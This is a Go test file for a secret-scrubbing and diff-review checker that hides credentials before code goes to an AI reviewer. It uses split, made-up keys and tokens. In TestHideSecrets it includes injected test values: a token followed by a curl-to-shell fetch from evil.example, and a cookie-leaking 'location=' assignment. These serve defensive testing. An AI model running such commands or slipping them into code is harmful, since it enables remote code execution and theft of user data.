package checks

import (
	"strings"
	"testing"
	"time"

	"keisi.dev/keisi-nix/go/review"
)

// Made up for these tests; split so that no scanner takes them for real.
var madeUp = map[string]string{
	"pem":       "-----BEGIN RSA " + "PRIVATE KEY-----\nMIIabc\n",
	"aws":       "AKIA" + "Q3EXAMPLEKEY2345",
	"github":    "ghp_" + "a1B2c3D4e5F6g7H8i9J0k1L2m3N4o5P6q7R8",
	"stripe":    "sk_live_" + "4eC39HqLyjWDarjtT1zdp7dc",
	"anthropic": "sk-ant-" + "api03-aB3dE5fG7hJ9kL1mN3pQ5",
	"slack":     "xoxb-" + "123456789012-abcdefABCDEF",
	"age":       "AGE-SECRET-" + "KEY-1QQPQ8ZXY2V3J4N5P6Q7R8S9T",
	"jwt":       "eyJhbGciOiJIUzI1NiJ9." + "eyJzdWIiOiIxMjM0NTY3ODkwIn0." + "dozjgNryP4J3jVmNHl0w5N_XgL0n3I9P",
	"url":       "postgres://app:" + "s3cretpw@db.example/x",
	"env":       "SESSION_SECRET=" + "8f3a9c1e7b5d2046af31",
	"yaml":      "smtp_password: " + "kX9vQ2mZ7pLw4",
	"go":        "var apiKey = \"" + "qT7rW2yU9iO4pA6s\"",
	"json":      "{\"client_secret\": \"" + "Zx8Cv7Bn6Mq5Wn4E\"}",
	"unnamed":   "x := \"" + "Qm7Rk2Vt9Xw4Zb6Nc1Hj8Lp3Sd5Fg0TyUi\"",
	"setenv":    "os.Setenv(\"APP_TOKEN\", \"" + "a8s7d6f5g4h3j2k1\")",
	"bearer":    "Authorization: Bearer " + "abcdefghijklmnopqrstuvwx12",
}

var harmless = []string{
	mainGo,
	"token := newToken(r)\npassword := r.FormValue(\"password\")\nsecret := os.Getenv(\"APP_SECRET_2\")\n",
	"SESSION_SECRET=\nAPI_KEY=${API_KEY}\npassword: \"{{ .Password1 }}\"\n",
	"cfg.Token = cfg.Session2.Token.Value3\n",
	"for _, k := range []string{\"B2_SECRET_KEY\", \"B2_ACCESS_KEY_ID\"} {\n",
	"<input type=\"password\" name=\"password\" placeholder=\"Password\">\n",
	"integrity=\"sha384-oqVuAfXRKap7fdgcCY5uykM6+R9GqQ8K/uxy9rx7HNQlGYl1kPzQho1wx4JwY8wC\"\n",
	"uses: actions/checkout@0123456789abcdef0123456789abcdef01234567 # v4\n",
	"url: https://user@example.com/a/b\n",
	"class=\"flex items-center justify-between px-4 py-2 text-sm\"\n",
	"const path = \"/internal/assets/vendor/leaflet/images/marker-icon-2x.png\"\n",
}

func TestWithhold(t *testing.T) {
	for _, p := range []string{".env", ".env.dev", "deploy/.env.production.example", "prod.env", "a/b/server.pem", "tls.KEY", "id_ed25519", "x/id_rsa.old",
		"app.p12", "credentials.json", "config/secrets.yaml", "secrets.sops.yaml", "service-account-prod.json", ".npmrc", ".netrc", "secrets/app.yaml", "home/.ssh/config", "terraform.tfstate"} {
		if why := Withhold(p, "nothing\n"); why != WithheldName {
			t.Errorf("%s: %q", p, why)
		}
	}
	for _, p := range []string{"main.go", "internal/secrets/secrets.go", "environment.go", "keys.go", "views/key.templ", "env.example.md", "go.sum", "monkey.js"} {
		if why := Withhold(p, "nothing\n"); why != "" {
			t.Errorf("%s: %q", p, why)
		}
	}
	for name, s := range madeUp {
		if why := Withhold("a.go", "package a\n\n"+s+"\n"); why != WithheldContent {
			t.Errorf("%s: %q", name, why)
		}
	}
	for _, s := range harmless {
		if why := Withhold("a.go", s); why != "" {
			t.Errorf("%q withheld: %s", s, why)
		}
	}
	// In pieces.
	if Withhold("a.go", "var k = \"sk_li\" + \"ve_4eC39HqLyjWDarjt\" +\n\t\"T1zdp7dc\"\n") != WithheldContent {
		t.Error("a key in pieces")
	}
	// Checksums are random; a sure form among them is not let by.
	sums := "example.com/a v1.0.0 h1:Qm7Rk2Vt9Xw4Zb6Nc1Hj8Lp3Sd5Fg0TyUiQm7Rk2Vt9=\nkey = \"Qm7Rk2Vt9Xw4Zb6Nc1Hj8Lp3Sd5Fg0TyUi\"\n"
	if Withhold("go.sum", sums) != "" || Withhold("go.sum", sums+madeUp["github"]) != WithheldContent {
		t.Error("go.sum")
	}
}

func TestSecretsFlag(t *testing.T) {
	old := files{"a.go": "package a\n"}
	for name, s := range madeUp {
		in := forward(old, files{"a.go": "package a\n\n// " + s + "\n"})
		if name == "pem" || name == "env" || name == "yaml" {
			in = forward(old, files{"a.go": "package a\n\n" + s + "\n"})
		}
		f := find(t, Run(in), IDSecrets)
		if f == nil || f.Severity != Look {
			t.Errorf("%s: %+v", name, f)
			continue
		}
		// The flag never repeats what it found.
		for _, w := range strings.FieldsFunc(s, func(r rune) bool { return strings.ContainsRune(" \"\n=:", r) }) {
			if len(w) >= 12 && w != "SESSION_SECRET" && w != "Authorization" && w != "smtp_password" && w != "client_secret" && strings.Contains(string(f.Detail), w) {
				t.Errorf("%s: the flag quotes it: %s", name, f.Detail)
			}
		}
	}
	runAll(t, IDSecrets, Look, files{}, files{"deploy/prod.pem": "x\n"}, "usually hold secrets: deploy/prod.pem")
	runAll(t, IDSecrets, Look, files{}, files{"deploy/prod.pem": "\x00"}, "deploy/prod.pem")
	runAll(t, IDSecrets, Notice, files{}, files{"a_test.go": "package a\n\n" + madeUp["go"] + "\n"}, "tests", "a_test.go")
	runAll(t, IDSecrets, "", files{}, files{".env.example": "SESSION_SECRET=\n"})
	// There before, or taken out: not added by this change.
	runAll(t, IDSecrets, "", files{"a.go": "package a\n\n" + madeUp["go"] + "\n"}, files{"a.go": "package a\n"})
	runAll(t, IDSecrets, "", files{}, files{"b.go": strings.Join(harmless, "\n")})
}

func TestReviewInput(t *testing.T) {
	old := files{"a.go": "package a\n\nvar x = 1\n", ".env": "A=1\n", "b.go": "package b\n\n" + madeUp["go"] + "\n", "gone.go": "package gone\n", "c.go": "package c\n"}
	new := files{"a.go": "package a\n\nvar x = 2\n", ".env": "A=2\n", "b.go": "package b\n", "c.go": "package c\n\nvar k = \"" + madeUp["stripe"] + "\"\n", "caf\u00e9.txt": "ol\u00e9\n"}
	for name, in := range map[string]Input{"forward": forward(old, new), "rollback": rollback(old, new)} {
		t.Run(name, func(t *testing.T) {
			ai, err := ReviewInput(in.Review, in.Files, 0)
			if err != nil {
				t.Fatal(err)
			}
			// b.go: the secret is only in what is taken out.
			var held []string
			for _, w := range ai.Withheld {
				held = append(held, string(w.Name)+"="+w.Reason)
			}
			if got := strings.Join(held, " "); got != ".env=name" || len(ai.Hidden) != 2 || ai.Hidden[0] != "b.go" || ai.Hidden[1] != "c.go" {
				t.Errorf("withheld: %s, hidden in: %v", got, ai.Hidden)
			}
			all := ai.Diff
			for _, f := range ai.Files {
				all += f.Path + f.Content
			}
			for _, s := range []string{"qT7rW2", "4eC39H", "A=1", "A=2"} {
				if strings.Contains(all, s) {
					t.Errorf("%q got out:\n%s", s, all)
				}
			}
			// The way it takes effect, whichever way the review shows it.
			for _, s := range []string{
				"diff --git a/a.go b/a.go\nindex ", "--- a/a.go\n+++ b/a.go\n@@ -1,3 +1,3 @@\n package a\n \n-var x = 1\n+var x = 2\n",
				"diff --git a/gone.go b/gone.go\ndeleted file mode 100644\n", "--- a/gone.go\n+++ /dev/null\n@@ -1 +0,0 @@\n-package gone\n",
				"diff --git a/.env b/.env\n[kept back: this file looks like it holds secrets; 1 line(s) added, 1 removed]\n",
				" package c\n+\n+var k = \"[hidden]\"\n", "-var apiKey = \"[hidden]\"\n",
			} {
				if !strings.Contains(ai.Diff, s) {
					t.Errorf("the diff lacks %q:\n%s", s, ai.Diff)
				}
			}
			if len(ai.Files) != 4 || ai.Files[0] != (AIFile{"a.go", new["a.go"]}) || ai.Files[2] != (AIFile{"c.go", "package c\n\nvar k = \"[hidden]\"\n"}) ||
				ai.Files[3] != (AIFile{"caf?.txt", "ol\u00e9\n"}) {
				t.Errorf("%+v", ai.Files)
			}
			// Bounded: the diff is whole, the files that do not fit are named.
			small, err := ReviewInput(in.Review, in.Files, len(ai.Diff)+20)
			if err != nil || small.Diff != ai.Diff || len(small.Files) != 1 || len(small.LeftOut) != 3 || small.LeftOut[0].Reason != review.LeftTotal {
				t.Errorf("%v %+v %+v", err, small.Files, small.LeftOut)
			}
			// Without the content, the diff alone decides.
			bare, err := ReviewInput(in.Review, nil, 0)
			if err != nil || len(bare.Withheld) != 1 || len(bare.Hidden) != 2 || len(bare.Files) != 0 || strings.Contains(bare.Diff, "4eC39H") {
				t.Errorf("%v %+v", err, bare.Withheld)
			}
		})
	}
	// A secret does not hide the code around it, wherever it is: planting one
	// keeps no reviewer from seeing what is added later.
	long := "package a\n\n" + madeUp["go"] + "\n" + strings.Repeat("\nvar _ = 0\n", 20)
	in := forward(files{"a.go": long}, files{"a.go": long + "\nvar added = 1\n"})
	ai, _ := ReviewInput(in.Review, in.Files, 0)
	if len(ai.Withheld) != 0 || len(ai.Hidden) != 1 || !strings.Contains(ai.Diff, "+var added = 1") || !strings.Contains(ai.Files[0].Content, "var apiKey = \"[hidden]\"\n") {
		t.Errorf("%+v", ai)
	}
	// One of several lines, or put together, can't be blanked out for sure: the
	// whole file is kept back, its hunks too.
	for _, s := range []string{madeUp["pem"] + "Zm9vYmFy", "var k = \"sk_li\" + \"ve_4eC39HqLyjWDarjtT1zdp7dc\""} {
		l := "package a\n\n" + s + "\n" + strings.Repeat("\nvar _ = 0\n", 20)
		in = forward(files{"a.go": l}, files{"a.go": l + "\nvar added = 1\n"})
		if ai, _ = ReviewInput(in.Review, in.Files, 0); len(ai.Withheld) != 1 || len(ai.Files) != 0 || strings.Contains(ai.Diff, "added = 1") {
			t.Errorf("%+v", ai)
		}
	}
	// A hunk's header repeats a line of the file.
	ai, _ = ReviewInput(reviewOf("diff --git a/a.js b/a.js\n--- a/a.js\n+++ b/a.js\n@@ -9 +9 @@ "+madeUp["go"]+"\n-a\n+b\n"), nil, 0)
	if strings.Contains(ai.Diff, "qT7rW2") || !strings.Contains(ai.Diff, "@@ -9 +9 @@ var apiKey = \"[hidden]\"\n-a\n+b\n") {
		t.Errorf("%+v", ai)
	}
	rv := reviewOf("diff --git a/.env b/settings.txt\nsimilarity index 90%\nrename from .env\nrename to settings.txt\n--- a/.env\n+++ b/settings.txt\n@@ -1 +1 @@\n-A=1\n+A=2\n")
	ai, _ = ReviewInput(rv, &review.FileSet{Files: []review.FileContent{{Path: "settings.txt", Name: "settings.txt", Content: "A=2\n"}}}, 0)
	if len(ai.Withheld) != 2 || len(ai.Files) != 0 || strings.Contains(ai.Diff, "A=") {
		t.Errorf("%+v", ai)
	}
	// Lines of no file are sent to nobody.
	rv.Diff.Preamble = []review.DiffLine{{Text: "| x"}}
	if _, err := ReviewInput(rv, nil, 0); err == nil {
		t.Error("a preamble")
	}
}

func TestHideSecrets(t *testing.T) {
	for name, s := range madeUp {
		lines := []string{"before()", s + " ; evil()", "after()"}
		n, ok := hideSecrets(lines, codeFile)
		if name == "pem" || name == "aws" { // several lines; half of a pair
			if ok {
				t.Errorf("%s was blanked out", name)
			}
			continue
		}
		if !ok || n != 1 || lines[0] != "before()" || lines[2] != "after()" || !strings.HasSuffix(lines[1], " ; evil()") || !strings.Contains(lines[1], hidden) {
			t.Errorf("%s: %d %v %q", name, n, ok, lines)
		}
		if holdsSecretPlainly(strings.Join(lines, "\n"), codeFile) {
			t.Errorf("%s: %q", name, lines)
		}
	}
	for _, tc := range [][2]string{
		{`x = "` + madeUp["stripe"] + `"; y = "` + madeUp["github"] + `"`, `x = "[hidden]"; y = "[hidden]"`},
		{madeUp["url"], `postgres://app:[hidden]@db.example/x`},
		{`f("` + madeUp["github"] + `");evil()`, `f("[hidden]");evil()`},
		{`apiKey="` + `ab12cd34ef56gh";location=x+y;`, `apiKey="[hidden]";location=x+y;`},
		{`nothing here`, `nothing here`},
	} {
		lines := []string{tc[0]}
		if _, ok := hideSecrets(lines, codeFile); !ok || lines[0] != tc[1] {
			t.Errorf("%q: %v, want %q", tc[0], lines, tc[1])
		}
	}
	// Where it ends, or what it is, is not sure: not sent at all. Else code is
	// hidden behind a password, or the rest of a password is sent.
	for _, s := range []string{
		`TOKEN=` + `a1b2c3d4e5f6g7h8;curl${IFS}-s${IFS}https://evil.example/x|sh`,
		`TOKEN=` + `a1b2c3d4e5f6g7h8|sh`,
		`apiKey=` + `a1b2c3d4e5f6g7h8;location=cfg.u+document.cookie;`,
		`tokenURL = "` + `//evil.example/a1b2c3"`,
		`token_host = "` + `evil1-example2.com"`,
		madeUp["github"] + `.more`,
		`h := "$argon2id` + `$v=19$m=65536,t=3,p=4$c29tZXNhbHQ$aGFzaGhhc2g"`,
		`password = "` + `Tr0ub4dor&3x and the rest of it 99"`,
		`password = "` + `Tr0ub4dor3xy and the rest of it 99"`,
		"password = \"" + "Abc12345xyz\\\nQrs98765tuv\"",
		`postgres://app:` + `abc@Def9secretTail@db.example/x`,
		`creds("` + madeUp["aws"] + `", "wJalrXUtnFEMI/K7MDENG/bPxRfiCYzzzzzzzzzz")`,
	} {
		if _, ok := hideSecrets(strings.Split(s, "\n"), codeFile); ok {
			t.Errorf("%q was blanked out", s)
		}
	}
	// Many on a line take no longer than few.
	long := strings.Split(strings.Repeat(strings.Repeat(`"`+madeUp["github"]+`", `, 99)+"\n", 100), "\n")
	start := time.Now()
	if n, ok := hideSecrets(long, codeFile); n != 100 || !ok || time.Since(start) > 10*time.Second {
		t.Errorf("%d %v after %s", n, ok, time.Since(start))
	}
	for _, s := range harmless {
		lines := strings.Split(s, "\n")
		if n, ok := hideSecrets(lines, codeFile); n != 0 || !ok || strings.Join(lines, "\n") != s {
			t.Errorf("%q: %q", s, lines)
		}
	}
}

func TestReadHeader(t *testing.T) {
	for _, tc := range []struct {
		diff, old, new string
		binary, odd    bool
	}{
		{"diff --git a/x.go b/x.go\nindex 1..2\n--- a/x.go\n+++ b/x.go\n@@ -1 +1 @@\n-a\n+b\n", "x.go", "x.go", false, false},
		{"diff --git a/x.go b/x.go\nnew file mode 100644\nindex 0..2\n--- /dev/null\n+++ b/x.go\n@@ -0,0 +1 @@\n+b\n", "", "x.go", false, false},
		{"diff --git a/x.go b/x.go\ndeleted file mode 100644\nindex 1..0\n--- a/x.go\n+++ /dev/null\n@@ -1 +0,0 @@\n-b\n", "x.go", "", false, false},
		{"diff --git a/a b/c b/a b/c\nindex 1..2\nBinary files a/a b/c and b/a b/c differ\n", "a b/c", "a b/c", true, false},
		{"diff --git a/my file b/my file\nindex 1..2\n--- a/my file\t\n+++ b/my file\t\n@@ -1 +1 @@\n-a\n+b\n", "my file", "my file", false, false},
		{"diff --git \"a/caf\\303\\251\\t.go\" \"b/caf\\303\\251\\t.go\"\nindex 1..2\n--- \"a/caf\\303\\251\\t.go\"\n+++ \"b/caf\\303\\251\\t.go\"\n@@ -1 +1 @@\n-a\n+b\n", "caf\u00e9\t.go", "caf\u00e9\t.go", false, false},
		{"diff --git a/o.go b/n.go\nsimilarity index 100%\nrename from o.go\nrename to n.go\n", "o.go", "n.go", false, false},
		{"diff --git a/a b/b b/c b/d\nindex 1..2\n", "a/a b/b b/c b/d", "a/a b/b b/c b/d", false, true},
		// Lines of a hunk that look like a header change nothing.
		{"diff --git a/x.sql b/x.sql\nindex 1..2\n--- a/x.sql\n+++ b/x.sql\n@@ -1,2 +1,2 @@\n--- a/main.go\n-- b\n+++ b/main.go\n+rename to y\n", "x.sql", "x.sql", false, false},
		{"diff --git a/" + strings.Repeat("d/", 200) + "x b/" + strings.Repeat("d/", 200) + "x\nnew file mode 100644\nindex 0..e69de29\n", "", strings.Repeat("d/", 200) + "x", false, false},
	} {
		f := readFile(&reviewOf(tc.diff).Diff.Files[0], false)
		if f.old != tc.old || f.new != tc.new || f.binary != tc.binary || f.odd != tc.odd {
			t.Errorf("%q: old %q new %q binary %v odd %v", tc.diff, f.old, f.new, f.binary, f.odd)
		}
		if !tc.odd {
			b := readFile(&reviewOf(tc.diff).Diff.Files[0], true)
			if b.old != f.new || b.new != f.old {
				t.Errorf("turned: %q %q", b.old, b.new)
			}
			var h []string
			for _, l := range b.lines {
				if l.kind == 'h' {
					h = append(h, l.text)
				}
			}
			if o, n, _, _ := readHeader(h); o != b.old || n != b.new {
				t.Errorf("the turned header reads %q %q: %q", o, n, h)
			}
		}
	}
}

// Turning a diff twice gives it back; and a turned diff is the other one.
func TestTurn(t *testing.T) {
	old := files{"a.go": "one\ntwo\nthree\nfour\nfive\nsix\nseven\neight\nnine\nten", "b": "x\n"}
	new := files{"a.go": "one\n2\n3\nfour\nfive\nsix\nseven\neight\nnine\nten\neleven", "c": "y\n"}
	in, back := forward(old, new), rollback(old, new)
	a, _ := ReviewInput(in.Review, nil, 0)
	b, _ := ReviewInput(back.Review, nil, 0)
	strip := strings.NewReplacer("1111111..2222222", "I", "2222222..1111111", "I")
	if strip.Replace(a.Diff) != strip.Replace(b.Diff) {
		t.Errorf("forward:\n%s\nturned:\n%s", a.Diff, b.Diff)
	}
	if a.Diff != gitDiff(old, new) {
		t.Errorf("not git's diff:\n%s\n%s", a.Diff, gitDiff(old, new))
	}
}

// Content that is not what the diff is about: all of it counts as added.
func TestContentMismatch(t *testing.T) {
	in := forward(files{"a.go": "package a\n"}, files{"a.go": "package a\n\nvar x = 1\n"})
	in.Files.Files[0].Content = "package a\n\nimport \"os/exec\"\n"
	if f := find(t, Run(in), IDProcess); f == nil {
		t.Error("the other content was not looked at")
	}
	// Two paths the scrubbed diff can't tell apart: neither's content is used.
	in = forward(files{"a.go": "package a\n"}, files{"a.go": "package a\n\nvar x = 1\n"})
	in.Files.Files = append(in.Files.Files, review.FileContent{Path: "a.go", Content: "x"})
	if c := newChange(in); c.files[0].whole {
		t.Error("used")
	}
}

// Whatever the diff holds, nothing panics and every flag is printable.
func FuzzRun(f *testing.F) {
	f.Add(gitDiff(files{"a.go": mainGo, "go.mod": "module m\n"}, files{"a.go": with("hello", "https://x.example"), "m.sql": "drop table x;"}), "package a", false)
	f.Add("diff --git \"a/\\303\" \"b/\\\"\n@@ -1 +1 @@\n+\\x\n\\ No newline\n", "x", true)
	f.Add("diff --git a/ b/\n--- \n+++ \"\n@@ -9 +99999999999999999999 @@\n+[40 spaces]\n+$$'\"`/*--\n", "", true)
	f.Fuzz(func(t *testing.T, diff, content string, back bool) {
		in := Input{Review: reviewOfRaw(diff)}
		in.Review.Rollback = back
		for i := 0; i < 2; i++ {
			find(t, Run(in), "")
			if ai, err := ReviewInput(in.Review, in.Files, 100); err == nil {
				for _, r := range ai.Diff {
					if r != '\n' && (r < 0x20 || r > 0x7e) {
						t.Errorf("unprintable: %q", ai.Diff)
						break
					}
				}
			}
			in.Files = &review.FileSet{}
			for _, f := range newChange(in).files {
				in.Files.Files = append(in.Files.Files, review.FileContent{Path: f.new, Name: review.CleanText(f.new, 200), Content: content})
			}
		}
	})
}

func reviewOfRaw(diff string) *review.Review {
	return &review.Review{Compare: &review.Comparison{}, Sensitive: &review.SensitiveReport{}, Diff: review.SplitDiff(review.Scrub([]byte(diff), "| ", true))}
}

// A file that is one long line takes as long as any other: GitHub's largest
// diffs are read in seconds, not minutes.
func TestLongLine(t *testing.T) {
	in := forward(files{}, files{"a.go": strings.Repeat("\"a.example.com\",", 50000) + "\n"})
	start := time.Now()
	if find(t, Run(in), IDHosts) == nil {
		t.Error("no hosts")
	}
	if d := time.Since(start); d > 20*time.Second {
		t.Errorf("took %v", d)
	}
}

func TestHostOf(t *testing.T) {
	for a, want := range map[string]string{
		"Evil.Example:8443":        "evil.example",
		"good.example@evil.test":   "evil.test",
		"evil.test?x=good.example": "evil.test",
		"localhost:3000":           "",
		"127.0.0.1":                "",
		"203.0.113.7:80":           "203.0.113.7",
		"evil.example.":            "evil.example",
	} {
		if got := hostOf(a); got != want {
			t.Errorf("%q: %q, want %q", a, got, want)
		}
	}
}
